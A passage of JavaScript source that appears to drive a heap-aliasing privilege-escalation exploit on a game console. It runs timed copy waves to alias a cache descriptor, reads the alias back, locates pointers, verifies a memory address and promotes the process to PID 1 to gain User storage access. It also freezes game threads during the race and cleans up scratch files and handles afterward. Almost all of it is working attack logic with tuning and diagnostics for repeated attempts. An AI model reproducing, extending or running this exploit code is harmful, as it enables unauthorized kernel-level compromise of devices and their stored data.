        await log("Re-sweep skipped: the snapshot did not pass its readback checks.");
        return {ok: false};
    }

    const release = await releaseNeighborsAndFindPointers({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        extraStorages: releaseSetup.extraStorages,
        baseline: resweepBaseline, helpers
    });

    handles.extraStorages = release?.extraStorages ||
        releaseSetup.extraStorages || [];

    await logPointerSearchVerdict(release);

    return {ok: release?.ok === true, release};
}

/** S18 and S19: qualify the address plan, then prove the root identity by reading it back. */
async function qualifyAddressPhase(ctx) {
    const {config, helpers, handles} = ctx;

    ctx.attemptState.addressAttempted = true;

    await log("Verifying the memory address...");

    const addressStartedAt = Date.now();

    ctx.workerStateSafe = false;

    const address = await qualifyAddressPlan({
        config, helpers, addressCopy: ctx.addressCopy,
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        collectTimingProfile: true,
        reportProgress: isVerboseLogging() ? reportAddressProgress : null,
        shouldStop: () => ctx.runControl?.stopRequested === true,
        pointerCandidates: ctx.release.pointerCandidates,
        primeHex: ctx.candidate.primeHex,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle
    });

    const addressElapsedMs = Date.now() - addressStartedAt;
    const readyForPromotion = hasVerifiedAddressPlan(address);

    ctx.address = address;
    ctx.workerStateSafe = address?.addressCopy?.workerStateSafe === true;
    ctx.attemptState.addressQualified = readyForPromotion;
    ctx.attemptState.addressFailureReason = address?.addressFailureReason || null;

    if (readyForPromotion) {
        await log("MEMORY ADDRESS VERIFIED");
    } else {
        await log(createAddressFailureMessage(address));
    }

    for (const message of formatAddressResults(address, addressElapsedMs)) {
        if (isVerboseLogging()) {
            await verboseLog(message);
        }
    }

    handles.domainSession = address.domainSession;
    ctx.addressCopy = address?.addressCopy || ctx.addressCopy;

    if (ctx.runControl?.stopRequested) {
        ctx.attemptState.stoppedByUser = true;
        await stopWithCleanup(ctx, {
            reason: "Stopped by user during address qualification after the current wave; remaining scans were skipped.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.addressCopy?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true,
            domainSession: address.domainSession
        });
        return false;
    }

    if (!readyForPromotion) {
        await stopWithCleanup(ctx, {
            reason: "Address or root identity was not fully verified; PID promotion was skipped.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.addressCopy?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true,
            domainSession: address.domainSession
        });
        return false;
    }

    return true;
}

/**
 * S20: write the PID fields and prove User storage access. A retained promotion
 * keeps its endpoint open, so this phase takes the light cleanup path and skips
 * the full retirement.
 */
/** The attempt labels the pre-promotion geometry snapshot prints beside the allocator dump. */
function geometrySnapshotFeatures(ctx) {
    const {attemptState, config} = ctx;
    const bursts = attemptState.classPageBursts?.bursts;

    return {
        attempt: ctx.runControl?.currentAttempt ?? null,
        markerOffset: attemptState.markerOffset,
        burstPages: attemptState.burstPages ?? null,
        burstHeld: Array.isArray(bursts) ? bursts.length : 0,
        guardCount: config.GUARD_ROLES.length,
        guardRoles: config.GUARD_ROLES,
        guardDelays: config.guardDelays,
        fragmentRoles: config.FRAGMENT_ROLES,
        payloadBytes: config.PAYLOAD_BYTES,
        anchorGroups: attemptState.anchorGroups || 0,
        aliasStepsCompleted: attemptState.aliasStepsCompleted || 0,
        copyWaves: attemptState.copyWaves || 0,
        copyGroupDelta: attemptState.copyGroupDelta ?? null,
        aliasReadbackState: attemptState.aliasReadbackState ?? null,
        aliasSwapTarget: attemptState.aliasSwapTarget ?? null,
        aliasReadbackMiss: attemptState.aliasReadbackMiss ?? null,
        aliasLandingSlot: attemptState.aliasLandingSlot ?? null,
        canaryFlipWaves: attemptState.canaryFlipWaves ?? null,
        canaryTypeFlipWaves: attemptState.canaryTypeFlipWaves ?? null,
        canaryReadFailWaves: attemptState.canaryReadFailWaves ?? null,
        pinWaves: attemptState.pinWaves || 0,
        warmupWaves: attemptState.warmupWaves || 0,
        pinCost: attemptState.pinCost ?? null,
        baselineVector: attemptState.baselineVector || ctx.heapBaseline || null,
        aliasEntryState: attemptState.aliasEntryState || null,
        pinStateAfter: attemptState.pinStateAfter || null,
        copyEndState: attemptState.copyEndState || null
    };
}

async function promotePidOne(ctx) {
    const {attemptState, config, helpers, handles} = ctx;
    const address = ctx.address;

    await log("Checking access to user storage...");

    ctx.workerStateSafe = false;

    const promotion = await runPromotionStep({
        config, addressPlan: address.addressPlan,
        addressCopy: address.addressCopy,
        addressReadVerified: address.addressReadVerified,
        candidateHandle: handles.candidateHandle,
        domainSession: handles.domainSession,
        geometryFeatures: geometrySnapshotFeatures(ctx),
        helpers, rootStageVerified: address.rootStageVerified,
        verifiedIdentityTargets: address.verifiedIdentityTargets,
        workerStateSafe: address.addressCopy.workerStateSafe,
        readCounters: () => readAllocationCounters(handles.rootSession, ctx.pktBuf),
    });

    const outcome = promotion?.promotionOutcome || {};

    ctx.promotion = promotion;
    ctx.workerStateSafe = promotion?.workerStateSafe === true;
    ctx.addressCopy = promotion?.addressCopy || address.addressCopy;
    recordPromotionOutcome(attemptState, promotion);

    await log(formatPromotionPidSummary(outcome, promotion.promotionAttempted));
    await log(formatPromotionUserTestSummary(outcome, promotion.promotionAttempted));
    await logMilestone(createPermissionMessage(attemptState.permissionProven));

    if (isVerboseLogging()) {
        await verboseLog(formatPromotionResult(promotion, address, handles));
    }

    await thawThreadFreeze(attemptState, "the promotion");
    await releaseHeldClassPages(attemptState, "the promotion");

    if (!outcome.promotionRetained) {
        return true;
    }

    await beginCleanupLog(attemptState);
    ctx.cleanupAttempted = true;

    const lightCleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: ctx.scratch.SCRATCH_DIR,
        auxiliaryStorageHandle: handles.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement: false,
        candidateCacheRetired: false,
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: true,
        domainSession: handles.domainSession,
        keepDomainSessionOpen: true,
        extentTriggerHandle: handles.extentTriggerHandle,
        extraStorages: cleanupExtraStorages(handles),
        pinHandle: handles.pinHandle,
        rootClones: handles.rootClones,
        rootSession: handles.rootSession,
        saveClones: handles.saveClones,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle,
        temporaryHandle: 0,
        triggerHandle: handles.triggerHandle,
        workerStateSafe: promotion.workerStateSafe
    });

    attemptState.promotionRetained = true;
    attemptState.retainedEndpointActive = true;
    attemptState.workersQuiesced = promotion.workerStateSafe === true;
    attemptState.lightCleanup = lightCleanup;
    attemptState.lightCleanupVerified = Boolean(lightCleanup.cleanupVerified &&
        outcome.contentFsHandleClosed !== false &&
        outcome.contentFsDomainObjectClosed !== false);
    attemptState.workerStateSafe = lightCleanup.workerStateSafe;
    attemptState.primaryCleanupAttempted = lightCleanup.attempted === true;
    attemptState.primaryCommitVerified =
        lightCleanup.commitTransport === 0 && lightCleanup.commitResult === 0;
    attemptState.primaryScratchCleanupVerified =
        lightCleanup.attempted === true &&
        lightCleanup.deleteTransport === 0 && lightCleanup.deleteResult === 0 &&
        lightCleanup.commitTransport === 0 && lightCleanup.commitResult === 0;
    attemptState.primaryHandlesClosed = Boolean(lightCleanup.attempted === true &&
        lightCleanup.handlesClosed === lightCleanup.expectedHandles &&
        (lightCleanup.closeErrors || []).length === 0);

    ctx.workerStateSafe = lightCleanup.workerStateSafe;

    if (isVerboseLogging()) {
        await verboseLog(formatCleanupResult(lightCleanup,
                                             lightCleanup.workerStateSafe));
    }

    return false;
}

/** S21 and S22: retire the candidate cache, close every remaining handle, and record the final verdict. */
async function retireAndRunFinalCleanup(ctx) {
    const {attemptState, handles, helpers} = ctx;
    const promotion = ctx.promotion;

    await beginCleanupLog(attemptState);

    ctx.workerStateSafe = false;
    attemptState.workersQuiesced = false;

    const retired = await retireCandidateCacheAndClose({
        helpers, addressCopy: ctx.addressCopy,
        candidateCacheNeedsRetirement:
            Boolean(attemptState.candidateCacheRetirementRequired ||
            ctx.addressCopy.candidateCacheNeedsRetirement),
        candidateHandle: handles.candidateHandle,
        handleLabel: aliasStorageLabel(attemptState),
        rootSession: handles.rootSession,
        retireRetainedEndpoint: promotion.retireRetainedEndpoint,
        workerStateSafe: promotion.workerStateSafe
    });

    attemptState.workersQuiesced = retired?.workersQuiesced === true;
    attemptState.retainedEndpointActive =
        Boolean(retired?.addressCopy?.retainedEndpointActive);

    ctx.workerStateSafe = retired?.workerStateSafe === true;
    ctx.addressCopy = retired?.addressCopy || ctx.addressCopy;

    if (isVerboseLogging()) {
        await verboseLog(formatRetirementResult(retired, aliasStorageLabel(attemptState)));
    }

    handles.candidateHandle = retired.candidateHandle;
    ctx.cleanupAttempted = true;

    const cleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: ctx.scratch.SCRATCH_DIR,
        auxiliaryStorageHandle: handles.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement:
            Boolean(attemptState.candidateCacheRetirementRequired ||
            retired.addressCopy.candidateCacheNeedsRetirement),
        candidateCacheRetired: retired.candidateCacheRetired,
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: retired.addressCopy.retainedEndpointActive,
        domainSession: handles.domainSession,
        extentTriggerHandle: handles.extentTriggerHandle,
        extraStorages: cleanupExtraStorages(handles),
        pinHandle: handles.pinHandle,
        rootClones: handles.rootClones,
        rootSession: handles.rootSession,
        saveClones: handles.saveClones,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle,
        temporaryHandle: 0,
        triggerHandle: handles.triggerHandle,
        workerStateSafe: retired.workerStateSafe
    });

    if (isVerboseLogging()) {
        await verboseLog(formatCleanupResult(cleanup, retired.workerStateSafe));
    }

    recordCleanupState(attemptState, {retired, cleanup},
                       retired.workerStateSafe,
                       Boolean(retired.addressCopy?.candidateCacheNeedsRetirement));
}

// ----- Stop-and-cleanup orchestration -----

/**
 * The guarded cleanup every failure path runs through. It retires the candidate
 * cache while a handle is still open, deletes `save:/hole`, closes the remaining
 * handles, and records the verdict on the attempt.
 */
async function stopWithCleanup(ctx, {
    reason,
    addressCopy = null,
    candidateCacheNeedsRetirement = false,
    workerStateSafe = true,
    domainSession = null
}) {
    const {attemptState, helpers, handles, scratch} = ctx;

    ctx.cleanupAttempted = true;
    await beginCleanupLog(attemptState);

    /*
     * A worker may still hold its buffers when cleanup throws, so the allocation
     * scope stays alive until the guarded fallback cleanup has finished.
     */
    attemptState.workersQuiesced = false;

    await logMilestone("Stopping reason: " + reason);

    const requestedAddressCopy = addressCopy || ctx.addressCopy;
    const retirementRequested = candidateCacheNeedsRetirement ||
        attemptState.candidateCacheRetirementRequired;

    let retired = {
        addressCopy: requestedAddressCopy,
        candidateHandle: handles?.candidateHandle || 0,
        candidateCacheRetired: Boolean(requestedAddressCopy?.candidateCacheRetired),
        workerStateSafe: Boolean(workerStateSafe),
        workersQuiesced: Boolean(workerStateSafe)
    };

    if (retired.candidateHandle) {
        retired = await retireCandidateCacheAndClose({
            helpers, addressCopy: requestedAddressCopy,
            candidateCacheNeedsRetirement: retirementRequested ||
                Boolean(requestedAddressCopy?.candidateCacheNeedsRetirement),
            candidateHandle: retired.candidateHandle,
            handleLabel: aliasStorageLabel(attemptState),
            rootSession: handles?.rootSession || 0,
            retireRetainedEndpoint: null,
            workerStateSafe: Boolean(workerStateSafe)
        });

        if (isVerboseLogging()) {
            await verboseLog(formatRetirementResult(retired, aliasStorageLabel(attemptState)));
        }
    }

    await traceHeapCounters(handles?.rootSession || 0, ctx.pktBuf, "after-candidate-retire");

    const finalAddressCopy = retired.addressCopy || requestedAddressCopy || {};
    const finalWorkerStateSafe = Boolean(retired.workerStateSafe ?? workerStateSafe);

    /*
     * Every stop before the neighbour openings still has the game threads paused: a clean miss
     * is the common one. The save-mount delete and commit then run on this thread while the
     * game is frozen, and a frozen game thread can hold the save-FS lock the delete needs: the
     * synchronous send never returns and the console freezes at CLEANUP: delete /hole. The hit
     * path already runs its cleanup on a live game (the thaw after the neighbour openings).
     * The candidate cache is retired above, so the heap is back to the state the hit path gives
     * the game before its cleanup; thaw before any filesystem operation.
     */
    await thawThreadFreeze(attemptState, "before the cleanup filesystem operations");

    const cleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: scratch?.SCRATCH_DIR,
        auxiliaryStorageHandle: handles?.auxiliaryStorageHandle || 0,
        candidateCacheNeedsRetirement: retirementRequested ||
            Boolean(finalAddressCopy.candidateCacheNeedsRetirement),
        candidateCacheRetired: Boolean(retired.candidateCacheRetired ||
            finalAddressCopy.candidateCacheRetired),
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: Boolean(finalAddressCopy.retainedEndpointActive),
        domainSession: domainSession || handles?.domainSession || null,
        extentTriggerHandle: handles?.extentTriggerHandle || 0,
        extraStorages: cleanupExtraStorages(handles),
        pinHandle: handles?.pinHandle || 0,
        rootClones: handles?.rootClones || [],
        rootSession: handles?.rootSession || 0,
        saveClones: handles?.saveClones || [],
        savedHandle: handles?.savedHandle || 0,
        storageHandle: handles?.storageHandle || 0,
        temporaryHandle: getTemporaryHandleForCleanup(handles),
        triggerHandle: handles?.triggerHandle || 0,
        workerStateSafe: finalWorkerStateSafe
    });

    if (isVerboseLogging()) {
        await verboseLog(formatCleanupResult(cleanup, finalWorkerStateSafe));
    }

    recordCleanupState(attemptState, {retired, cleanup}, workerStateSafe,
                       Boolean(retirementRequested ||
            addressCopy?.candidateCacheNeedsRetirement));
}

/**
 * Verbose stage probe for the post-copy allocation question: one honest read of the full
 * counter vector, printed as c3/c5/c7/c9, plus the full sixteen-slot vector and, when a
 * reference snapshot is given, the delta against it. No decision consumes it; it only
 * records which stage moves which counter.
 */
async function traceHeapCounters(rootSession, pktBuf, label, reference = null) {
    if (!rootSession || !pktBuf) {
        return;
    }

    if (isVerboseLogging()) {
        const counters = readAllocationCounters(rootSession, pktBuf);

        await verboseLog(formatHeapTraceLine(label, counters));

        if (Array.isArray(counters)) {
            await verboseLog("HEAP VECTOR: " + label + " · " + formatCounterVector(counters) +
                (reference ? " · delta=" + formatCounterDeltaVector(reference, counters) : ""));
        }
    }
}

// ----- Pipeline state helpers -----

/**
 * Everything a single attempt builds, named once. `handles` is filled in place
 * instead of being rebuilt with a spread, so every phase sees the same object.
 */
function createAttemptContext({attemptState, config, helpers, runControl}) {
    return {
        address: null,
        addressCopy: null,
        alias: null,
        attemptState,
        buffers: null,
        candidate: null,
        cleanupAttempted: false,
        config,
        handles: {},
        heapBaseline: null,
        helpers,
        packets: null,
        pktBuf: 0,
        promotion: null,
        rawScheduling: null,
        release: null,
        renamePathBuffers: null,
        runControl,
        scratch: null,
        waves: null,
        workerStateSafe: true
    };
}

async function logHeapBaseline(heapBaseline) {
    let counters = "unavailable";

    if (heapBaseline) {
        counters = heapBaseline.map(value => value.toString(16)).join(",");
    }

    /*
     * Counter 3 is the state fingerprint that predicts the release churn: 0x4000 to
     * 0x40000 aliased at every offset tried, 0xb8000 returned almost no cache hold and
     * never flipped. Counter 4 and 9 belong to the same buffer manager, so the line
     * carries all three; the full vector stays on the verbose line.
     */
    await log("Heap baseline: counter5=" + formatHeapCounter(heapCounterAt(heapBaseline, 5)) +
        " · state=" + formatHeapCounter(heapCounterAt(heapBaseline, 3)) +
        " · c4=" + formatHeapCounter(heapCounterAt(heapBaseline, 4)) +
        " · c9=" + formatHeapCounter(heapCounterAt(heapBaseline, 9)));

    if (isVerboseLogging()) {
        await verboseLog("Heap baseline counters: " + counters);
    }
}

/**
 * What the tick calibration found. The rate is a build property that every microsecond gate
 * depends on, so a run that adopted a measured value and a run that kept the built-in one must
 * not read the same in a log weeks later.
 */
function formatTickCalibration(calibration) {
    const rate = formatTickHz(calibration.hz);
    const previous = formatTickHz(calibration.previousHz);
    const span = Math.round(calibration.sleepNs / 1000000) + " ms";

    if (!calibration.ok) {
        const reading = calibration.ticks > 0
            ? "read " + rate + " over " + span
            : "counted no tick over " + span;

        return "Tick frequency: the calibration " + reading +
            ", outside the plausible range; keeping the built-in " + previous + ".";
    }

    if (!calibration.adopted) {
        return "Tick frequency: measured " + rate + " over " + span +
            ", within " + Math.round(TICK_CALIBRATION_KEEP_WITHIN * 100) +
            "% of the built-in " + previous + "; timing keeps the built-in.";
    }

    return "Tick frequency: measured " + rate + " over " + span +
        " (shortest of " + calibration.samples + "), replacing the built-in " + previous +
        "; the timing gates now use the measured rate.";
}

/**
 * What this run is for, printed before the first wave in verbose mode. Two lines: the name the log
 * will carry, then the settings that change what a log means when it is read weeks later.
 */
function formatRunContext(config) {
    const mode = "direct alias";
    const stops = config.BENCH_STOP_AFTER === "alias" ? "alias readback" : "PID 1 promotion";

    let intent = config.RUN_INTENT;

    if (!intent) {
        intent = "unnamed " + mode + " run up to the " + stops;
    }

    const settings = [
        "mode=" + mode,
        "stops after=" + stops,
        "alias=0x" + config.ALIAS_OFFSET.toString(16)
    ];

    settings.push("warmup=0");
    settings.push("trigger=" + Math.round(DEFAULT_TRIGGER_DELAY_NS / 1000) + "µs");

    if (config.BENCH_STOP_AFTER !== "off") {
        settings.push("bench-stop=" + config.BENCH_STOP_AFTER);
    }

    if (Number.isInteger(config.HIT_REPLAY_ATTEMPTS) && config.HIT_REPLAY_ATTEMPTS > 0) {
        settings.push("hit-replay=" + config.HIT_REPLAY_ATTEMPTS);
    }

    if (Number.isInteger(config.BLIND_RESWEEP_ATTEMPTS) && config.BLIND_RESWEEP_ATTEMPTS > 0) {
        settings.push("blind-resweep=" + config.BLIND_RESWEEP_ATTEMPTS);
    }

    if (Array.isArray(config.guardDelays) && config.guardDelays.length) {
        settings.push("guards=" + config.guardDelays
            .map((delay) => Math.round(Number(delay) / 1000) + "µs").join(","));
    }

    const maxCycles = Number.isInteger(config.REGIME_DRAIN_MAX_CYCLES)
        ? config.REGIME_DRAIN_MAX_CYCLES : 0;

    settings.push("regime-gate=target 0x" + config.REGIME_TARGET_C3.toString(16) +
        " · max " + maxCycles + " cycles");

    return ["Run: " + intent, "Settings: " + settings.join(" · ")];
}

/** Name the candidate storage verdict in one place, so callers stop repeating the same three branches. */
function createCandidateStorageMessage(candidate) {
    if (!candidate?.candidateHandle || !candidate?.primeHex) {
        const reason = candidate?.failureReason
            ? " (" + candidate.failureReason.replace(/-/g, " ") + ")" : "";

        return "Candidate storage is unavailable" + reason + ".";
    }

    if (candidate.failureReason) {
        return "Candidate storage verification failed (" +
            candidate.failureReason.replace(/-/g, " ") + ").";
    }

    return "Candidate storage is ready.";
}

/** Resources the address scan reads back, gathered once and passed to both the copy and the analysis bags. */
function buildAnalysisResources(ctx, aliasSource) {
    const {config, handles, packets, scratch, waves} = ctx;

    return {
        config, REQ: packets.REQ,
        clearPkt: packets.clearPkt,
        clearSendIndex: waves.clearSendIndex,
        gates: waves.gates,
        pinFirstWaveQualified: aliasSource.pinFirstWaveQualified === true,
        pinHandle: aliasSource.pinHandle || 0, pinPkt: packets.pinPkt,
        pinSendIndex: waves.pinSendIndex,
        pktBuf: ctx.pktBuf, prePkt: packets.prePkt,
        preSendIndex: waves.preSendIndex,
        rootSession: handles.rootSession,
        sendIndices: waves.sendIndices,
        canaryPath: scratch.canaryPath,
        savedHandle: handles.savedHandle,
        setupPath: scratch.setupPath, setupPkt: scratch.setupPkt
    };
}

/** Everything the copy waves need, plus the fields the address phases read later. */
function buildAddressCopy(ctx, aliasSource) {
    const {config, handles, packets, scratch, waves} = ctx;
    /* The direct pin phase builds this bag before the candidate exists, and the
     * context starts that field as null, so a destructuring default is not enough. */
    const candidate = ctx.candidate || {};

    return stampAliasResults({
        config,
        REQ: packets.REQ,
        dirtyFilePath: scratch.dirtyFilePath,
        dirtyWriteBuf: aliasSource.dirtyWriteBuf,
        dirtyWritePkt: aliasSource.dirtyWritePkt,
        gates: waves.gates, pinPkt: packets.pinPkt,
        pktBuf: ctx.pktBuf, rawScheduling: ctx.rawScheduling,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        sendIndices: waves.sendIndices,
        triggerHandle: handles.triggerHandle,
        vmWave: waves.vmCopyExecutor || null,
        vmSeries: waves.vmSeriesExecutor || null,
        waveData: waves.waveData,
        waveExtra: waves.waveExtra,
        workerResources: waves.workerResources,
        fragmentBufs: ctx.buffers.fragmentBufs,
        triggerBuf: ctx.buffers.triggerBuf,
        aliasControlHex: candidate.aliasControlHex,
        primeHex: candidate.primeHex,
        readbackBaselines: candidate.readbackBaselines,
        analysis: buildAnalysisResources(ctx, aliasSource)
    }, ctx.alias);
}

/**
 * Stamp the copy results into the bag the later phases read. Those fields start
 * empty because the bag is built before the copy waves run.
 */
function stampAliasResults(copy, alias) {
    copy.candidateCacheNeedsRetirement = Boolean(alias?.candidateCacheNeedsRetirement);
    copy.copyWavesTotal = alias?.copyWavesTotal || 0;
    copy.wavesJoined = alias?.wavesJoined || 0;
    copy.wavesStarted = alias?.wavesStarted || 0;
    copy.workerStateSafe = alias?.workerStateSafe === true;

    /*
     * The alias result carries the prime bytes read back after the copy; cleanup reads them
     * from here to decide whether the candidate cache can be verified or has to stay untouched.
     */
    if (alias?.primeHex) {
        copy.primeHex = alias.primeHex;
    }

    return copy;
}

/** Compare the heap counter against the attempt baseline. When it moves, the alias almost certainly landed. */
async function logHeapStateBeforeAlias(ctx) {
    const counters = readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    const counter5 = counters ? counters[5] : null;

    let delta = null;

    if (counter5 !== null && ctx.heapBaseline) {
        delta = counter5 - ctx.heapBaseline[5];
    }

    const counter3 = heapCounterAt(counters, 3);
    const startCounter3 = heapCounterAt(ctx.heapBaseline, 3);
    let deltaC3 = null;

    if (counter3 !== null && startCounter3 !== null) {
        deltaC3 = counter3 - startCounter3;
    }

    ctx.attemptState.aliasEntryState = counters || null;

    if (isVerboseLogging()) {
        await logMilestone("Heap before memory alias: counter5=" + formatHeapCounter(counter5) +
            "; delta-vs-attempt-start=" + formatHeapDelta(delta) +
            "; state=" + formatHeapCounter(counter3) +
            "; delta-c3-vs-start=" + formatHeapDelta(deltaC3) +
            "; c4=" + formatHeapCounter(heapCounterAt(counters, 4)) +
            "; c9=" + formatHeapCounter(heapCounterAt(counters, 9)));
    }
}

/**
 * Pause the game's threads for the critical phase when the config asks for it.
 *
 * The freeze lands after the alias-entry counters are read and before the first copy wave, so the
 * gate that refuses a wide-open heap still measures a running game. The paused handles live on
 * the attempt state because cleanup runs from there and a thread left paused keeps its lock.
 * Handles that answer ResultBusy are remembered on the run control, so later freezes of the run
 * skip them instead of asking the kernel again.
 */
async function applyThreadFreeze(ctx) {
    const skipHandles = ctx.runControl?.busyThreadHandles;
    const freeze = freezeGameThreads(skipHandles);

    if (!freeze.ok) {
        await log("FREEZE: skipped (" + freeze.error + "); the game keeps running.");
        return;
    }

    ctx.attemptState.frozenThreads = freeze.paused;
    ctx.attemptState.threadFreezeNodes = freeze.nodes;

    const unexpected = freeze.refused.filter((entry) => !isUnpausableActivityResult(entry.rc));
    const skipped = Array.isArray(freeze.skipped) ? freeze.skipped : [];
    const busyCount = freeze.refused.length - unexpected.length + skipped.length;

    if (skipHandles) {
        for (const entry of freeze.refused) {
            if (isUnpausableActivityResult(entry.rc)) {
                skipHandles.add(entry.handle);
            }
        }
    }

    await log("FREEZE: " + freeze.paused.length + " of " + freeze.nodes + " game threads paused" +
        (busyCount > 0 ? ", " + busyCount + " busy" : "") +
        (unexpected.length > 0 ? ", " + unexpected.length + " refused" : "") +
        " · thaw after the neighbor openings.");

    if (unexpected.length > 0) {
        if (isVerboseLogging()) {
            await verboseLog("FREEZE refusals: " + unexpected.map((entry) =>
                "handle=0x" + entry.handle.toString(16) + "/prio=" + entry.priority + "/rc=0x" +
                entry.rc.toString(16)).join(" · "));
        }
    }
}

/**
 * Give back the class-2 pages the alias phase held.
 *
 * They stay held past the alias on purpose: the address-header copies that run during discovery
 * write into the same descriptor array and must see the geometry the marker offset was calibrated
 * on (ALIAS-46). Idempotent, and called from the attempt cleanup as well.
 */
async function releaseHeldClassPages(attemptState, reason) {
    const held = attemptState?.classPageBursts;

    if (!held || !Array.isArray(held.bursts) || !held.bursts.length) {
        return;
    }

    const released = releaseClassPageBursts(held.bursts, held.pktBuf);

    attemptState.classPageBursts = null;

    await log("CLASS PAGE: " + released.released + " held page(s) released after " + reason +
        (released.transports.some((transport) => transport !== 0)
            ? " · close=0x" + released.transports.map((code) => code.toString(16)).join(",") : "") + ".");
}

/**
 * Put every thread the freeze paused back to Runnable. Symmetry is mandatory and idempotent: the
 * attempt loop calls this from its cleanup path as well.
 */
async function thawThreadFreeze(attemptState, reason) {
    const paused = attemptState?.frozenThreads;

    if (!Array.isArray(paused) || !paused.length) {
        return;
    }

    attemptState.frozenThreads = null;

    const thaw = resumeGameThreads(paused);

    await log("THAW: " + thaw.resumed.length + " of " + paused.length + " game threads resumed after " +
        reason + (thaw.ok ? "." : "; " + thaw.failed.length + " refused."));

    if (!thaw.ok) {
        if (isVerboseLogging()) {
            await verboseLog("THAW refusals: " + thaw.failed.map((entry) =>
                "handle=0x" + entry.handle.toString(16) + "/rc=0x" + entry.rc.toString(16)).join(" · "));
        }
    }
}

function formatHeapDelta(delta) {
    if (delta === null) {
        return "unavailable";
    }

    if (delta < 0) {
        return "-0x" + (-delta).toString(16);
    }

    return "+0x" + delta.toString(16);
}

/**
 * Read the alias back through the candidate storage. A copy that reported
 * success but still reads back "original" or "displaced" is not usable at the
 * calibrated offset, so the attempt stops before memory discovery.
 */
async function confirmAliasReadback(ctx, alias) {
    if (!alias?.aliasInstalled) {
        return true;
    }

    await traceHeapCounters(ctx.handles.rootSession, ctx.pktBuf, "after-copy",
                            ctx.attemptState.aliasEntryState);

    const readback = ctx.helpers.inspectCandidateCacheAlias(ctx.handles.candidateHandle, {
        config: ctx.config,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex,
        readbackBaselines: ctx.candidate.readbackBaselines
    });

    ctx.attemptState.aliasReadbackState = readback.state;
    ctx.attemptState.aliasReadbackMiss = readback.miss ?? null;
    ctx.attemptState.aliasLandingSlot = readback.slot ?? null;
    ctx.attemptState.aliasProbe = {afterCopy: readback.state};

    /* Normal mode prints the verdict alone; the verbose line keeps the bytes, slots and miss. */
    if (isVerboseLogging()) {
        await logMilestone(formatAliasReadbackDetails(readback, ctx.config.MARKER_OFFSET));
    } else {
        await logMilestone(formatAliasReadbackVerdict(readback));
    }

    if (readback.state === "aliased") {
        await closeUnusedAliasHandles(ctx);
        return true;
    }

    await logStorageAliasCrossRead(ctx);
    await logPinAliasCrossRead(ctx);
    await logAbsorberAliasCrossRead(ctx);

    /*
     * An intact candidate array says nothing about the slab above the anchor: when the class-51
     * stock ran out before the absorber (or before the pin, or at the primary storage), chunk 0
     * of that slab belonged to that handle and the header landed in its array. The alias exists,
     * just on another handle, so the chain continues on the one the cross-read found. A rescue
     * attempt can present several absorber witnesses; the first aliased one owns the header.
     */
    const swapTarget = ctx.helpers.pickAliasSwapTarget(ctx.attemptState.pinAliasCrossRead,
                                                       ctx.attemptState.absorberAliasCrossReads,
                                                       ctx.attemptState.storageAliasCrossRead);

    if (swapTarget) {
        if (await applyAliasSwap(ctx, swapTarget)) {
            await closeUnusedAliasHandles(ctx);
            return true;
        }

        /*
         * A witness answered aliased but the swap could not take it. Closing that handle
         * through the plain close path is what leaves a short release behind, so retire it
         * through the cache invalidation path first. A failure there stops the attempt
         * unsafe, leaving the handle open for a hard reboot instead of leaking it.
         */
        const witnessRetirement = await retireUnswappedAliasWitness(ctx, swapTarget,
                                                                    alias?.workerStateSafe === true);

        if (!witnessRetirement.ok) {
            await log("Alias witness retirement was not confirmed (" +
                (witnessRetirement.failureReason || "unknown") +
                "); leaving the mutated handle open for a hard reboot.");
            await stopWithCleanup(ctx, {
                reason: "The alias witness could not be retired safely after the swap failed.",
                candidateCacheNeedsRetirement: Boolean(alias?.candidateCacheNeedsRetirement),
                workerStateSafe: false
            });
            return false;
        }

        if (witnessRetirement.retired) {
            await log("Alias witness: the " + swapTarget +
                " cache was invalidated and closed; the attempt stops without closing a mutated handle.");
        }
    }

    /*
     * The readback compares 16 bytes per block, so a copy that landed one descriptor away
     * reads back as `original` with every descriptor intact. Hunt the header through the
     * same handle before the attempt is retired: the offset it returns is the calibration
     * the readback cannot give, and a clean miss bounds the window that was searched.
     */
    const prefixProbe = ctx.helpers.findCacheAliasPrefix({
        blocks: ctx.config.ALIAS_READBACK_SLOTS,
        candidateHandle: ctx.handles.candidateHandle,
        config: ctx.config
    });

    ctx.attemptState.aliasPrefixProbe = prefixProbe;

    if (isVerboseLogging()) {
        await verboseLog(formatAliasPrefixProbe(prefixProbe));
    }

    await traceHeapCounters(ctx.handles.rootSession, ctx.pktBuf, "after-readback");

    await stopWithCleanup(ctx, {
        reason: "Cache copy waves completed, but candidate readback did not confirm the alias.",
        candidateCacheNeedsRetirement:
            Boolean(alias?.candidateCacheNeedsRetirement),
        workerStateSafe: alias?.workerStateSafe === true
    });
    return false;
}

/**
 * Re-read slot 0 of the cache array, one descriptor at a time.
 *
 * The alias lives in one descriptor of a ten-entry array indexed by `(offset >> 14) % 10`, so a
 * later read in the same bucket overwrites it, and a blind sweep looks exactly like a copy that
 * never landed. Read back at each step so the two stay distinguishable. Reading the same bucket
 * again cannot evict the entry it is watching.
 */
function probeAliasSlotZero(ctx) {
    const readback = ctx.helpers.inspectCandidateCacheAlias(ctx.handles.candidateHandle, {
        config: ctx.config,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex,
        readbackBaselines: ctx.candidate.readbackBaselines,
        readbackSlots: 1
    });

